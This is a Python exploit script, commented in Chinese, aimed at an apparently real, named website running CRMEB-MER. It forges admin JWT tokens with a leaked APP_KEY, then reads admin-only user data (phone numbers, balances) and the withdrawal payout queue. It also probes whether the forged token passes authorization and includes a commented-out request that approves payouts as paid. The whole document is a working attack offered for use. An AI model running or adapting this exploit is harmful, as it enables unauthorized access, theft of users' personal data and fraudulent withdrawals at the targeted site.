#!/usr/bin/env python3
# CRMEB-MER /sys 管理端 JWT 只验签不验身份 -> 伪造 admin token 读管理数据 / 调提现审核放款
# 依赖: pip install requests
# 前置: 已知 .env 的 APP_KEY（如 /api/common/base64 任意文件读取所得）
import json, base64, hmac, hashlib, time, requests, urllib3
urllib3.disable_warnings()

T    = "https://www.zhonghuicang.cn"    # 目标站点
HOST = "www.zhonghuicang.cn"            # JWT iss/aud，必须是站点域名
KEY  = b"<APP_KEY from .env>"           # .env 里 APP_KEY= 后面的 32 位

# 必须直连：本机代理会换源 IP / 返回代理页，造成假阴性
S = requests.Session(); S.trust_env = False; S.verify = False

def b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge(jti=(1, "admin"), exp_off=31536000):
    now = int(time.time())
    head = {"typ": "JWT", "alg": "HS256"}
    body = {"iss": HOST, "aud": HOST, "iat": now, "nbf": now,
            "exp": now + exp_off, "jti": list(jti)}
    seg = b64u(json.dumps(head, separators=(",", ":")).encode()) + b"." + \
          b64u(json.dumps(body, separators=(",", ":")).encode())
    return (seg + b"." + b64u(hmac.new(KEY, seg, hashlib.sha256).digest())).decode()

H = {"X-Token": "Bearer " + forge()}

# 1) 管理员专属数据：用户手机号 / 可提现余额 / 结算余额（判据：200 且 data.count > 0）
print(S.get(T + "/sys/member_spec/profile/lst",
            params={"page": 1, "limit": 500}, headers=H).text[:400])

# 2) 出款队列：status=0 待审核，status=1 已打款
print(S.get(T + "/sys/member_spec/points/settle_withdraw_lst",
            params={"page": 1, "limit": 100}, headers=H).text[:400])

# 3) 鉴权对照：用不存在的 id 探测，无副作用
#    无 token -> {"status":400,"message":"请登录"}
#    伪造 token -> {"status":400,"message":"佣金结算记录不存在"}（已过鉴权）
print("no-token:", S.post(T + "/sys/member_spec/points/withdraw_audit/999999",
      headers={"Content-Type": "application/json"}, data='{"status":1}').text[:300])
print("forged  :", S.post(T + "/sys/member_spec/points/withdraw_audit/999999",
      headers={**H, "Content-Type": "application/json"}, data='{"status":1}').text[:300])

# 4) 真正过单：status=1 即终态「已打款」（先确认 extract_id 存在且当前 status=0）
# r = S.post(T + "/sys/member_spec/points/withdraw_audit/<extract_id>",
#            headers={**H, "Content-Type": "application/json"}, data='{"status":1}')
# print(r.status_code, r.text)